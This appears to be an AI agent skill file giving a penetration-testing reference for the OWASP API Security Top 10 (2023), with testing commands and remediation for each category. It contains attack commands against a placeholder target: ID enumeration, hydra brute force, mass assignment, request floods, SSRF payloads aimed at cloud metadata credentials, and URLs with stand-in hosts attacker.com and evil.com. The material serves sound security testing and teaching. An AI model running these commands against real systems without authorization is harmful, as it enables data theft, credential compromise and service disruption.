---
name: owasp-api-top-10-reference
description: >
  OWASP API Security Top 10 2023 covering API1-BOLA, API2-Broken Auth,
  API3-BOPLA, API4-Unrestricted Resource Consumption, API5-BFLA,
  API6-Unrestricted Sensitive Business Flows, API7-SSRF, API8-Security
  Misconfiguration, API9-Improper Inventory, API10-Unsafe Consumption.
  Use when testing APIs or referencing OWASP API Security Top 10.
---

# OWASP API Security Top 10 2023 Reference

## Purpose

Provide a practical reference for the OWASP API Security Top 10 (2023 edition)
to guide penetration testers in systematically identifying and exploiting API
vulnerabilities. Each category includes description, real-world examples,
testing commands, and remediation guidance.

## Prerequisites

- API documentation (Swagger/OpenAPI spec, Postman collection, or discovered endpoints)
- Proxy tool configured for API traffic interception (Burp Suite, mitmproxy)
- API testing tools installed (curl, httpie, Postman, ffuf)
- Valid API credentials for authenticated testing
- Understanding of the API authentication mechanism (API keys, OAuth, JWT)
- Network access to the API endpoints in scope

## Core Workflow

### Phase 1 -- API1: Broken Object Level Authorization (BOLA)

The most prevalent API vulnerability. APIs expose endpoints that handle object
identifiers, and authorization checks on object access are missing or flawed.

**Description:**
APIs often expose endpoints using object IDs (user IDs, order IDs, document IDs).
Without proper authorization checks, an attacker can access other users' objects
by simply modifying the identifier in the request.

**Testing Techniques:**
1. Identify endpoints with object identifiers:
   ```
   GET /api/v1/users/1001/profile
   GET /api/v1/orders/5432
   GET /api/v1/documents/abc-123
   ```
2. Test horizontal access by changing the identifier:
   ```
   # Authenticated as user 1001, request user 1002's data
   curl -H "Authorization: Bearer TOKEN" https://api.target.com/v1/users/1002/profile
   ```
3. Test with different identifier formats:
   ```
   # Sequential IDs
   /api/v1/users/1001 -> /api/v1/users/1002

   # UUIDs (enumerate if predictable or leaked)
   /api/v1/users/550e8400-e29b-41d4-a716-446655440000

   # Encoded IDs
   /api/v1/users/base64(1001)
   ```
4. Automate with Burp Intruder or ffuf:
   ```
   ffuf -u https://api.target.com/v1/users/FUZZ/profile \
     -H "Authorization: Bearer TOKEN" \
     -w /usr/share/seclists/Fuzzing/4-digits-0000-9999.txt \
     -fc 403,404
   ```
5. Test in PUT, PATCH, DELETE methods too, not just GET.

**Remediation:**
- Implement object-level authorization checks on every endpoint
- Use the authenticated user's session to determine access rights
- Prefer random, unpredictable identifiers (UUIDs) over sequential IDs
- Implement authorization middleware/framework rather than per-endpoint checks

### Phase 2 -- API2: Broken Authentication

Flaws in API authentication mechanisms that allow attackers to compromise
tokens or exploit implementation weaknesses.

**Testing Techniques:**
1. Test for weak token generation:
   ```
   # Request multiple tokens and check for predictability
   for i in $(seq 1 20); do
     curl -s -X POST https://api.target.com/auth/login \
       -d '{"user":"test","pass":"test"}' | jq '.token'
   done
   ```
2. Test JWT vulnerabilities:
   ```
   # Decode JWT
   echo "TOKEN" | cut -d'.' -f2 | base64 -d 2>/dev/null

   # Test none algorithm
   # Change header to {"alg":"none"} and remove signature

   # Test algorithm confusion (RS256 to HS256)
   # Use the public key as HMAC secret
   ```
3. Test for missing token validation:
   ```
   # Expired token
   curl -H "Authorization: Bearer EXPIRED_TOKEN" https://api.target.com/v1/resource

   # Modified token claims
   # Change user_id, role, or other claims in JWT payload

   # Empty or malformed token
   curl -H "Authorization: Bearer " https://api.target.com/v1/resource
   curl -H "Authorization: Bearer invalid" https://api.target.com/v1/resource
   ```
4. Test credential stuffing and brute force:
   ```
   hydra -L users.txt -P passwords.txt target.com https-post-form \
     "/api/auth/login:username=^USER^&password=^PASS^:Invalid credentials"
   ```
5. Test for token leakage in URLs, logs, or Referer headers.

**Remediation:**
- Use industry-standard authentication (OAuth 2.0, OpenID Connect)
- Implement rate limiting on authentication endpoints
- Validate JWT signatures, algorithms, expiration, and claims
- Use short-lived tokens with refresh token rotation
- Implement account lockout with progressive delays

### Phase 3 -- API3: Broken Object Property Level Authorization (BOPLA)

Combines the former "Excessive Data Exposure" and "Mass Assignment" into a
single category addressing property-level authorization failures.

**Testing Techniques:**
1. Test for excessive data exposure:
   ```
   # Check if API returns more data than the UI displays
   curl -H "Authorization: Bearer TOKEN" https://api.target.com/v1/users/me | jq .
   # Look for: internal IDs, email, phone, SSN, role, permissions, password hashes
   ```
2. Test for mass assignment:
   ```
   # Add extra properties to update requests
   curl -X PUT https://api.target.com/v1/users/me \
     -H "Authorization: Bearer TOKEN" \
     -H "Content-Type: application/json" \
     -d '{"name":"test","role":"admin","is_admin":true,"balance":99999}'
   ```
3. Test with different HTTP methods:
   ```
   # Try PATCH with partial updates including privileged fields
   curl -X PATCH https://api.target.com/v1/users/me \
     -H "Authorization: Bearer TOKEN" \
     -d '{"role":"admin"}'
   ```
4. Check API documentation for undocumented writable fields.
5. Compare response fields between different user roles.

**Remediation:**
- Return only the fields the client needs (explicit allowlist)
- Implement property-level authorization for write operations
- Use DTOs (Data Transfer Objects) to control serialization
- Never expose internal object properties in API responses
- Validate and allowlist acceptable properties in update operations

### Phase 4 -- API4: Unrestricted Resource Consumption

APIs that do not restrict the size or number of resources that can be
requested, leading to denial of service or cost exhaustion.

**Testing Techniques:**
1. Test pagination abuse:
   ```
   # Request excessive page sizes
   curl "https://api.target.com/v1/users?page=1&per_page=999999"
   curl "https://api.target.com/v1/users?limit=-1"
   ```
2. Test rate limiting:
   ```
   # Rapid request burst
   for i in $(seq 1 1000); do
     curl -s -o /dev/null -w "%{http_code}" https://api.target.com/v1/resource &
   done
   ```
3. Test resource-intensive operations:
   ```
   # Complex search queries
   curl "https://api.target.com/v1/search?q=a*&depth=100&include=all"

   # Large file uploads
   dd if=/dev/urandom bs=1M count=500 | curl -X POST -T - https://api.target.com/v1/upload

   # GraphQL complexity abuse
   curl -X POST https://api.target.com/graphql \
     -d '{"query":"{users{friends{friends{friends{name}}}}}"}'
   ```
4. Test for missing timeouts on long-running operations.
5. Test SMS/email bombing through notification endpoints.

**Remediation:**
- Implement rate limiting per user, IP, and API key
- Enforce maximum page sizes and query complexity limits
- Set request size limits and timeouts
- Implement cost budgets for cloud-based APIs
- Use GraphQL query depth and complexity limiters
- Implement CAPTCHA for unauthenticated resource-consuming endpoints

### Phase 5 -- API5: Broken Function Level Authorization (BFLA)

Unauthorized access to API functions, typically administrative endpoints,
due to missing role-based access controls.

**Testing Techniques:**
1. Test admin endpoints with regular user tokens:
   ```
   curl -H "Authorization: Bearer USER_TOKEN" https://api.target.com/v1/admin/users
   curl -H "Authorization: Bearer USER_TOKEN" https://api.target.com/v1/admin/config
   ```
2. Test HTTP method switching:
   ```
   # If GET is allowed, test POST, PUT, DELETE
   curl -X DELETE -H "Authorization: Bearer USER_TOKEN" \
     https://api.target.com/v1/users/1002
   ```
3. Discover hidden endpoints:
   ```
   ffuf -u https://api.target.com/v1/FUZZ \
     -H "Authorization: Bearer USER_TOKEN" \
     -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
     -fc 404
   ```
4. Test endpoint variations:
   ```
   /api/v1/users         -> /api/v1/admin/users
   /api/v1/users         -> /api/internal/users
   /api/v1/users         -> /api/v1/users/export
   /api/v1/user/profile  -> /api/v1/user/admin
   ```
5. Check for different behavior with HEAD, OPTIONS, or TRACE methods.

**Remediation:**
- Implement role-based access control at the API gateway level
- Deny by default -- explicitly grant access to each function per role
- Ensure admin endpoints are segregated and have additional authentication
- Implement centralized authorization middleware
- Regularly audit endpoint permissions against role definitions

### Phase 6 -- API6: Unrestricted Access to Sensitive Business Flows

APIs that expose business-critical flows without controls to prevent automated
abuse (bot attacks, business logic manipulation).

**Attack Scenarios:**
- Automated ticket/product purchasing (scalping)
- Mass account creation for spam or fraud
- Automated referral or coupon code abuse
- Competitive data scraping
- Automated review/rating manipulation

**Testing Techniques:**
1. Automate a business-critical flow:
   ```
   # Automate checkout process
   for i in $(seq 1 100); do
     curl -X POST https://api.target.com/v1/checkout \
       -H "Authorization: Bearer TOKEN" \
       -d '{"item_id":"limited-item","quantity":1}' &
   done
   ```
2. Test for missing bot detection on:
   - Account registration
   - Password reset
   - Coupon/promo code redemption
   - Review/comment submission
3. Check if API flows can be called out of sequence (skipping steps).
4. Test for race conditions in limited-resource operations.

**Remediation:**
- Implement bot detection (CAPTCHA, device fingerprinting)
- Add rate limiting per user on business-critical endpoints
- Enforce business rules server-side (purchase limits, cooldowns)
- Implement step validation to prevent flow manipulation
- Monitor for anomalous patterns (volume spikes, automated behavior)

### Phase 7 -- API7: Server-Side Request Forgery (SSRF)

APIs that fetch remote resources based on user-supplied URLs without
validating the destination.

**Testing Techniques:**
1. Identify URL parameters in API requests:
   ```
   POST /api/v1/webhook {"url": "https://attacker.com/callback"}
   POST /api/v1/import  {"source": "https://attacker.com/data.csv"}
   GET  /api/v1/proxy?url=https://attacker.com
   ```
2. Test for internal network access:
   ```
   curl -X POST https://api.target.com/v1/fetch \
     -d '{"url":"http://169.254.169.254/latest/meta-data/"}'
   curl -X POST https://api.target.com/v1/fetch \
     -d '{"url":"http://127.0.0.1:8080/admin"}'
   ```
3. Test cloud metadata endpoints:
   ```
   http://169.254.169.254/latest/meta-data/iam/security-credentials/  # AWS
   http://169.254.169.254/metadata/instance?api-version=2021-02-01    # Azure
   http://metadata.google.internal/computeMetadata/v1/                # GCP
   ```
4. Test bypass techniques:
   ```
   http://0x7f000001/         # Hex IP
   http://2130706433/         # Decimal IP
   http://127.1/              # Short IP
   http://[::1]/              # IPv6 loopback
   http://attacker.com@127.0.0.1/  # URL authority confusion
   ```

**Remediation:**
- Validate and allowlist permitted URL schemes and destinations
- Block requests to internal networks and cloud metadata endpoints
- Use a dedicated service for fetching external resources (proxy with restrictions)
- Implement network-level controls (firewall rules blocking metadata access)
- Disable unnecessary URL schemes (file://, gopher://, dict://)

### Phase 8 -- API8: Security Misconfiguration

Misconfigured API servers, frameworks, or infrastructure that expose
unnecessary attack surface.

**Testing Techniques:**
1. Check for verbose error responses:
   ```
   curl https://api.target.com/v1/nonexistent
   curl -X POST https://api.target.com/v1/users -d 'invalid-json'
   ```
2. Check CORS configuration:
   ```
   curl -H "Origin: https://evil.com" -I https://api.target.com/v1/resource
   ```
3. Check for unnecessary HTTP methods:
   ```
   curl -X OPTIONS https://api.target.com/v1/resource -I
   ```
4. Check for exposed debug endpoints:
   ```
   /api/debug, /api/health, /api/metrics, /api/swagger, /api/graphql
   ```
5. Verify security headers in API responses.
6. Test for HTTP method override:
   ```
   curl -X POST -H "X-HTTP-Method-Override: DELETE" https://api.target.com/v1/resource/1
   ```

**Remediation:**
- Harden API server configuration (disable debug, verbose errors)
- Implement restrictive CORS policies
- Disable unnecessary HTTP methods
- Remove development/debug endpoints from production
- Implement security headers and TLS

### Phase 9 -- API9: Improper Inventory Management

Lack of API inventory leading to exposed old versions, unpatched endpoints,
or undocumented APIs running in production.

**Testing Techniques:**
1. Discover API versions:
   ```
   ffuf -u https://api.target.com/FUZZ/users \
     -w <(echo -e "v1\nv2\nv3\nv4\napi\nlatest\nbeta\nstaging\ninternal") \
     -fc 404
   ```
2. Check for old API versions lacking security controls:
   ```
   # If /v2/ requires auth, does /v1/ also require it?
   curl https://api.target.com/v1/users
   ```
3. Discover undocumented endpoints:
   ```
   # Check for Swagger/OpenAPI spec
   curl https://api.target.com/swagger.json
   curl https://api.target.com/openapi.yaml
   curl https://api.target.com/api-docs

   # Brute-force endpoints
   ffuf -u https://api.target.com/v1/FUZZ \
     -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
   ```
4. Check for internal API endpoints exposed externally.
5. Look for API documentation on public code repositories.

**Remediation:**
- Maintain a complete API inventory with version tracking
- Deprecate and remove old API versions
- Apply consistent security controls across all API versions
- Use API gateways for centralized policy enforcement
- Implement API lifecycle management

### Phase 10 -- API10: Unsafe Consumption of APIs

The API trusts data from third-party APIs or external services without proper
validation, allowing supply chain attacks through API integrations.

**Testing Techniques:**
1. Identify third-party API integrations:
   - Webhooks from external services
   - Data imports from partner APIs
   - Payment processor callbacks
   - Social login providers
2. Test if the API validates responses from third-party services:
   ```
   # If the API processes webhook data, send malicious payloads
   curl -X POST https://api.target.com/v1/webhook/callback \
     -d '{"event":"payment","amount":-500,"user":"admin"}'
   ```
3. Test for injection through third-party data:
   - SQL injection in imported data fields
   - XSS in display names from OAuth providers
   - Command injection in webhook URLs
4. Test webhook signature validation:
   ```
   # Send webhook without valid signature
   curl -X POST https://api.target.com/v1/webhook \
     -H "X-Signature: invalid" \
     -d '{"event":"test"}'
   ```

**Remediation:**
- Validate all data from third-party APIs (input validation, schema validation)
- Verify webhook signatures and source IP allowlists
- Use TLS for all third-party API communications
- Implement timeouts and circuit breakers for external API calls
- Do not blindly trust external API response data

## Quick Reference

| Category | Risk | Primary Test |
|----------|------|--------------|
| API1 - BOLA | Object access bypass | Modify object IDs in requests |
| API2 - Broken Auth | Auth mechanism flaws | Test JWT, token handling, brute force |
| API3 - BOPLA | Property-level auth | Mass assignment, excessive data exposure |
| API4 - Resource Consumption | DoS, cost exhaustion | Pagination abuse, rate limit testing |
| API5 - BFLA | Function access bypass | Admin endpoints with user tokens |
| API6 - Sensitive Flows | Business logic abuse | Automate critical business flows |
| API7 - SSRF | Internal access | URL parameters pointing to internal hosts |
| API8 - Misconfiguration | Config weaknesses | CORS, verbose errors, debug endpoints |
| API9 - Improper Inventory | Shadow APIs | Version enumeration, old API discovery |
| API10 - Unsafe Consumption | Third-party trust | Webhook validation, imported data |

## Constraints

- API testing may cause rate limiting or account lockout -- coordinate with the client
- Automated fuzzing against production APIs requires explicit client approval
- GraphQL complexity testing can cause high server load -- use caution
- SSRF testing against cloud metadata can have compliance implications
- Some API vulnerabilities require multiple valid accounts to test (BOLA, BFLA)
- API behavior may differ between versions -- test all discovered versions
- REST, GraphQL, gRPC, and SOAP APIs require different testing approaches
- Rate limiting tests should be gradually escalated, not started at maximum volume
- Document the API specification version tested for reproducibility
- Testing business logic flows may trigger real transactions -- use test/sandbox environments
